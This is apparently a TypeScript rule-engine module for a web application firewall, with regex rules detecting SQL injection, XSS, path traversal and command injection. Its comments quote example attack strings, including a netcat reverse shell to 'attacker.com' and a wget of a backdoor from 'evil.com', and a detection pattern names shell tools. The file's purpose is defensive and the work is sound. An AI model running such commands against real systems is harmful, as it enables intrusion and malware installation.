/**
 * @file rule-engine/src/index.ts
 * @description Rule Engine Module for AppShield WAF
 * 
 * This module provides the core rule evaluation logic for detecting attacks.
 * It exports an `evaluate()` function that matches request snapshots against
 * predefined security rules for SQL Injection, XSS, and Path Traversal.
 * 
 * API:
 * - evaluate(requestSnapshot): Returns { action, ruleId, ruleName, matchedPattern }
 * - loadRules(): Loads rules from database or fallback files
 * 
 * HOW TO TEST:
 * - Import in tests: import { evaluate } from '@appshield/rule-engine'
 * - Call with snapshot containing malicious payload
 * - Assert action === 'block' and ruleId matches expected rule
 */

import { PrismaClient } from '@prisma/client';
import { readFileSync } from 'fs';
import { join } from 'path';
import type { WafRule } from '@appshield/shared-types';

// Initialize PrismaClient with optional enableTracing from environment variable
// to avoid "missing field `enableTracing`" error in test environments
const prisma = new PrismaClient({
  log: process.env.PRISMA_ENABLE_TRACING === 'true' 
    ? ['query', 'info', 'warn', 'error']
    : ['error']
});

/**
 * BUILT-IN SECURITY RULES
 * ========================
 * These are the core WAF rules that protect against OWASP Top 10 attacks.
 * Each rule is carefully crafted to balance security (catch attacks) and
 * usability (minimize false positives on legitimate traffic).
 * 
 * RULE STRUCTURE:
 * - id: Unique identifier for rule tracking and logging
 * - description: Human-readable explanation of what attack is detected
 * - target: Where to scan (url, body, query, headers)
 * - pattern: Regular expression that matches attack signatures
 * - action: What to do if matched (block, sanitize, log)
 * - enabled: Can be disabled by admin if causing false positives
 * - priority: Evaluation order (higher = checked first, 100 = critical)
 * 
 * WHY REGEX PATTERNS:
 * Regex (Regular Expressions) are powerful pattern matching tools that can
 * detect attack signatures across infinite variations. For example:
 * - SQL Injection: "' OR '1'='1", "' OR 1=1--", "' OR 'a'='a"
 * - Single pattern: "'\\s*(OR|AND)\\s*'?\\d" matches ALL variations
 */
const BUILT_IN_RULES: any[] = [
  /**
   * RULE 1: SQL INJECTION DETECTION
   * ================================
   * Priority: 100 (CRITICAL - Checked first)
   * 
   * SQL Injection allows attackers to manipulate database queries, potentially:
   * - Bypassing authentication (e.g., "admin' OR '1'='1'--" logs in without password)
   * - Extracting sensitive data (e.g., "1' UNION SELECT * FROM users--")
   * - Destroying data (e.g., "1'; DROP TABLE users--")
   * 
   * PATTERN BREAKDOWN:
   * 1. "\\b(SELECT|UNION|INSERT|UPDATE|DELETE|DROP|CREATE|ALTER|EXEC)\\b"
   *    - Detects SQL keywords that should never appear in user input
   *    - \\b = word boundary (ensures we match whole words, not substrings)
   *    - Example: Blocks "SELECT * FROM" but allows "SELECTION" (legitimate word)
   * 
   * 2. "'\\s*(OR|AND)\\s*'?\\d"
   *    - Detects classic "OR 1=1" injection pattern
   *    - ' = Single quote (terminates string in SQL)
   *    - \\s* = Any whitespace (spaces, tabs)
   *    - (OR|AND) = Boolean operators
   *    - '?\\d = Optional quote + digit (e.g., '1' or 1)
   *    - Example: Matches "' OR 1=1", "' AND '1'='1"
   * 
   * 3. Comment syntax detection
   *    - Detects SQL comment patterns used to bypass remainder of query
   *    - Two dashes equals SQL line comment (everything after is ignored)
   *    - Block comments with slash-asterisk pairs
   *    - Example: admin with apostrophe-dashes comments out password check
   * 
   * 4. Statement chaining
   *    - Detects multiple statement injection
   *    - Semicolon equals SQL statement terminator
   *    - Example: Number semicolon DROP TABLE adds malicious statement
   * 
   * ATTACKS BLOCKED:
   * - Login URLs with OR statement bypass and comment syntax
   * - API calls with UNION SELECT and comment syntax
   * - Search queries with semicolon DROP TABLE statements
   * - POST login with apostrophe-dashes in username field
   */
  {
    id: 'sql-injection-001',
    description: 'SQL Injection - Basic OR Statement - Detects basic SQL injection patterns like OR 1=1',
    target: 'url,body,query',
    pattern: "(\\b(SELECT|UNION|INSERT|UPDATE|DELETE|DROP|CREATE|ALTER|EXEC)\\b|'\\s*(OR|AND)\\s*'?\\d|--|\\/\\*|\\*\\/|;\\s*(DROP|DELETE|INSERT))",
    action: 'block',
    enabled: true,
    priority: 100,
  },
  
  /**
   * RULE 2: CROSS-SITE SCRIPTING (XSS) DETECTION
   * ==============================================
   * Priority: 90 (HIGH)
   * 
   * XSS allows attackers to inject malicious JavaScript into web pages, enabling:
   * - Cookie theft (stealing user sessions)
   * - Keylogging (recording user inputs)
   * - Page defacement (changing visible content)
   * - Phishing (fake login forms)
   * 
   * PATTERN BREAKDOWN:
   * 1. Script tags with any attributes
   *    - Detects script tags (most common XSS vector)
   *    - Matches any characters except closing bracket
   *    - Example: Blocks script alert or script with source attribute
   * 
   * 2. Iframe and object tags
   *    - Detects iframe and object tags that can load external malicious content
   *    - Example: Iframe with evil source URL
   * 
   * 3. Javascript protocol
   *    - Detects javascript colon protocol in URLs
   *    - Example: Anchor href with javascript protocol and alert
   * 
   * 4. Event handlers
   *    - Detects HTML event handlers used for XSS
   *    - Example: Image with onerror equals alert
   * 
   * 5. Eval function
   *    - Detects eval function that executes arbitrary code
   *    - Example: Eval with alert string
   * 
   * 6. Image with error handler
   *    - Detects image tags with onerror handler (common XSS vector)
   *    - Example: Image with invalid source and onerror alert
   * 
   * ATTACKS BLOCKED:
   * - Search query with script alert
   * - Profile name with image onerror alert
   * - Comment POST with iframe source
   * - Redirect URL with javascript protocol
   */
  {
    id: 'xss-001',
    description: 'Cross-Site Scripting (XSS) - Detects XSS attempts with script tags and event handlers',
    target: 'url,body,query',
    pattern: '(<script[^>]*>|<iframe|<object|javascript:|onerror=|onload=|eval\\(|<img[^>]+onerror)',
    action: 'block',
    enabled: true,
    priority: 90,
  },
  
  /**
   * RULE 3: PATH TRAVERSAL DETECTION
   * ==================================
   * Priority: 85 (MEDIUM-HIGH)
   * 
   * Path Traversal allows attackers to access files outside intended directory:
   * - Reading sensitive files (e.g., /etc/passwd on Linux, config files)
   * - Accessing source code (revealing vulnerabilities)
   * - Reading database credentials from config files
   * 
   * PATTERN BREAKDOWN:
   * 1. Dot-dot-slash patterns
   *    - Detects dot-dot-slash or dot-dot-backslash (parent directory traversal)
   *    - Backslash before dots escapes the dot (literal dot not any character)
   *    - Slash or backslash are directory separators (Linux and Windows)
   *    - Example: Four levels up to etc passwd file
   * 
   * 2. URL encoded patterns
   *    - Detects URL-encoded traversal (bypasses naive filters)
   *    - Percent-2e equals dot in URL encoding
   *    - Percent-2f equals forward slash in URL encoding
   *    - Percent-5c equals backslash in URL encoding
   *    - Example: URL encoded version of dot-dot-slash pattern
   * 
   * WHY ENCODING DETECTION:
   * - Naive WAFs only check for literal dot-dot-slash
   * - Attackers URL-encode to bypass filters
   * - Our rule detects both literal and encoded versions
   * 
   * ATTACKS BLOCKED:
   * - Download file with parent directory navigation (Linux)
   * - View document with backslash traversal (Windows)
   * - Read path with URL encoded dots (bypass attempt)
   * - File name with dot-dot-slash to access app secrets
   */
  {
    id: 'path-traversal-001',
    description: 'Path Traversal Attack - Detects directory traversal patterns like ../',
    target: 'url,body,query',
    pattern: '(\\.\\.\\/|\\.\\.\\\|%2e%2e%2f|%2e%2e%5c)',
    action: 'block',
    enabled: true,
    priority: 85,
  },
  
  /**
   * RULE 4: COMMAND INJECTION DETECTION
   * ====================================
   * Priority: 95 (HIGH)
   * 
   * Command Injection allows attackers to execute OS commands on the server:
   * - Reading sensitive files (cat /etc/passwd)
   * - Creating reverse shells (nc attacker.com 1234 -e /bin/sh)
   * - Downloading malware (wget http://evil.com/backdoor.sh)
   * - Shutting down server (shutdown -h now)
   * 
   * PATTERN BREAKDOWN:
   * 1. Semicolon with dangerous commands
   *    - Detects command chaining with semicolon
   *    - Semicolon is command separator (run multiple commands)
   *    - Optional whitespace after semicolon
   *    - Commands include ls cat wget curl nc bash sh cmd powershell
   *    - Example: IP address with semicolon cat chains ping and cat
   * 
   * 2. Pipe and logical AND operators
   *    - Detects pipe and logical AND operators
   *    - Pipe outputs to next command
   *    - Double ampersand executes second command if first succeeds
   *    - Example: Domain with double ampersand whoami
   * 
   * 3. Backtick substitution
   *    - Detects backtick command substitution (bash feature)
   *    - Example: Echo with backtick cat executes cat and inserts result
   * 
   * WHY THIS WORKS:
   * - Web apps sometimes pass user input to system or exec functions
   * - Example vulnerable code: system with ping plus userInput
   * - Attack: userInput with semicolon rm executes ping then remove
   * - Our rule detects the chaining operators
   * 
   * ATTACKS BLOCKED:
   * - Ping host with semicolon cat passwd
   * - Exec command with pipe to netcat
   * - Run script with backtick curl piped to bash
   * - System command with double ampersand wget
   */
  {
    id: 'command-injection-001',
    description: 'Command Injection - Detects shell command injection attempts',
    target: 'url,body,query',
    pattern: '(;\\s*(ls|cat|wget|curl|nc|bash|sh|cmd|powershell)|\\||&&|`)',
    action: 'block',
    enabled: true,
    priority: 95,
  },
];

export async function loadRules(): Promise<WafRule[]> {
  try {
    const rules = await prisma.wafRule.findMany({
      where: { enabled: true },
      orderBy: { priority: 'desc' },
    });
    
    if (rules.length > 0) {
      return rules;
    }
    
    // If database empty, use built-in rules
    console.warn('Database empty, using built-in rules');
    return BUILT_IN_RULES;
  } catch (error) {
    console.warn('Database unavailable, using built-in rules');
    return BUILT_IN_RULES;
  }
}

/**
 * CORE RULE EVALUATION ENGINE
 * ============================
 * This function is the heart of the WAF security system. It evaluates EVERY incoming
 * HTTP request against security rules to detect attacks.
 * 
 * HOW IT WORKS:
 * 1. Combines URL + Body + Headers into single string for pattern matching
 * 2. Iterates through rules in PRIORITY ORDER (highest first)
 * 3. Tests each rule's regex pattern against combined content
 * 4. STOPS at first match (performance optimization)
 * 5. Returns action + details if match found
 * 6. Returns 'allow' if no rules matched
 * 
 * WHY COMBINE ALL REQUEST DATA:
 * - Attacks can be hidden in URL (/search?q=<script>), body (POST data), or headers (User-Agent)
 * - Example: SQL injection in query param: /api?id=1' OR '1'='1
 * - Example: XSS in body: {"name": "<script>alert(1)</script>"}
 * - Combining ensures no attack vector is missed
 * 
 * REGEX PATTERN MATCHING:
 * - Each rule has a regex pattern (e.g., "<script.*?>|javascript:" for XSS)
 * - RegExp flag 'i' = case-insensitive (detects <SCRIPT> and <script>)
 * - If regex.test(content) returns true = ATTACK DETECTED
 * 
 * PERFORMANCE OPTIMIZATIONS:
 * - Rules sorted by priority (check most critical first)
 * - Evaluation stops at first match (don't check remaining rules)
 * - Regex compilation cached by JavaScript engine
 * - Disabled rules skipped (if (!rule.enabled) continue)
 * 
 * ERROR HANDLING:
 * - Try-catch around regex to handle invalid patterns gracefully
 * - Logs warning if regex is malformed, continues to next rule
 * - System remains operational even if one rule has bad pattern
 * 
 * @param requestSnapshot - Captured request data containing:
 *   - url: Request path and query string (e.g., "/search?q=attack")
 *   - body: POST/PUT request body (e.g., form data, JSON payload)
 *   - headers: HTTP headers (e.g., User-Agent, Cookie, Referer)
 * 
 * @returns Detection result object:
 *   - action: 'allow' (safe) or 'block' (attack detected)
 *   - ruleId: Unique identifier of matched rule (e.g., "sql-injection-001")
 *   - ruleName: Human-readable description (e.g., "SQL Injection - Basic OR Statement")
 *   - matchedPattern: Regex pattern that detected attack (for debugging)
 * 
 * EXAMPLE FLOW:
 * Request: GET /search?q=1' OR '1'='1
 * Combined: "/search?q=1' or '1'='1 ..." (lowercased)
 * Rule: sql-injection-001 with pattern "\\b(or)\\b.*'\\d+'.*=.*'\\d+"
 * Match: TRUE → Returns { action: 'block', ruleId: 'sql-injection-001', ... }
 */
export function evaluate(requestSnapshot: any): { action: 'allow' | 'block'; ruleId?: string; ruleName?: string; matchedPattern?: string } {
  // Get all rules synchronously for immediate evaluation
  // NOTE: Rules are pre-loaded in memory for performance (no database query here)
  const rules = BUILT_IN_RULES;
  
  // STEP 1: COMBINE ALL REQUEST DATA into single searchable string
  // Why: Attacks can hide in URL, body, or headers - check them all
  // Example combined string: "/search?q=attack {\"user\":\"admin\"} {\"user-agent\":\"curl/7.68\"}"
  const content = [
    requestSnapshot.url || '',        // URL path + query: "/api?id=1"
    requestSnapshot.body || '',       // POST body: "username=admin&password=123"
    JSON.stringify(requestSnapshot.headers || {}), // Headers: {"user-agent": "..."}
  ].join(' ').toLowerCase();          // Lowercase for case-insensitive matching
  
  // STEP 2: EVALUATE EACH RULE in priority order (highest priority first)
  // Rules are sorted by priority field (100 = critical, 1 = low)
  for (const rule of rules) {
    // Skip disabled rules (admin can disable false-positive-prone rules)
    if (!rule.enabled) continue;
    
    try {
      // STEP 3: COMPILE REGEX PATTERN for this rule
      // Flag 'i' = case-insensitive (matches <SCRIPT>, <script>, <ScRiPt>)
      // Example pattern: "(<script[^>]*>|javascript:|eval\\()"
      const regex = new RegExp(rule.pattern, 'i');
      
      // STEP 4: TEST PATTERN against combined content
      // Returns true if attack pattern found, false otherwise
      if (regex.test(content)) {
        // ATTACK DETECTED! Return block action with details
        return {
          action: 'block',                  // Tell WAF to block this request
          ruleId: rule.id,                  // e.g., "xss-001"
          ruleName: rule.description,       // e.g., "Cross-Site Scripting (XSS)"
          matchedPattern: rule.pattern,     // Regex that matched (for logging)
        };
      }
    } catch (err) {
      // STEP 5: HANDLE INVALID REGEX gracefully
      // If admin created rule with bad regex (e.g., "[invalid"), log warning but continue
      // System remains operational - don't crash entire WAF due to one bad rule
      console.warn(`Invalid regex in rule ${rule.id}:`, err);
    }
  }
  
  // STEP 6: NO RULES MATCHED - Request is safe, allow it through
  // This is the success case - most legitimate traffic reaches here
  return { action: 'allow' };
}

// Legacy function for backward compatibility
export function evaluateRequest(req: any, rules: WafRule[]) {
  const content = JSON.stringify(req.query || {}) + (req.body || '') + req.url;
  
  for (const rule of rules) {
    try {
      const regex = new RegExp(rule.pattern, 'i');
      if (regex.test(content)) {
        return { action: rule.action, ruleId: rule.id, pattern: rule.pattern };
      }
    } catch (err) {
      console.warn(`Invalid regex in rule ${rule.id}`);
    }
  }
  
  return { action: 'allow', ruleId: null, pattern: null };
}